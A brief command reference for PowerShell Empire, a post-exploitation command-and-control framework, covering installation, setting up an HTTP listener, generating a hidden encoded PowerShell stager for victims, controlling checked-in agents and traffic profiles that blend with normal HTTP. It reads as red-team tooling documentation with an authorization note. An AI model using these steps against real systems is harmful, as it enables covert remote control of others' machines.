# Introduction

+ PowerShell Empire is a post-exploitation and command-and-control (C2) framework.
+ It uses PowerShell (or Python) stagers and agents that beacon back over HTTP(S), SMB, and other channels.
+ Ships with Starkiller, a modern Electron GUI for Empire, for point-and-click operation.

# Commands

1. **Install the framework, start the server, then attach the CLI client:**
```bash
$ sudo apt install powershell-empire
$ sudo empire server
$ sudo empire client
```

2. **Create and configure a listener:**
```bash
$ uselistener http
$ set Host http://192.168.1.10
$ set Port 8080
$ execute
```

3. **Generate a stager for the listener:**
```bash
$ usestager launcher powershell
$ set Listener http
$ execute
```
+ This prints a `powershell -nop -w hidden -enc ...` one-liner to run on the victim.

4. **Interact with agents that check in:**
```bash
$ agents
$ interact ABC123
$ shell whoami
```

5. **Launch the Starkiller GUI instead of the CLI:**
```bash
$ starkiller
```
+ Default login: `empireadmin` with the password shown when the server starts.

## Options

+ `set Profile` controls the beacon traffic pattern to blend with normal HTTP.
+ `usestager` types: `launcher`, `DLL`, `macro`, `bash`, `hta`.

## Notes

+ Authorization: use Empire only against systems you are explicitly permitted to test.
+ Kali install: `apt install powershell-empire starkiller`.
+ Arch: `yay -S powershell-empire` and `yay -S starkiller`.

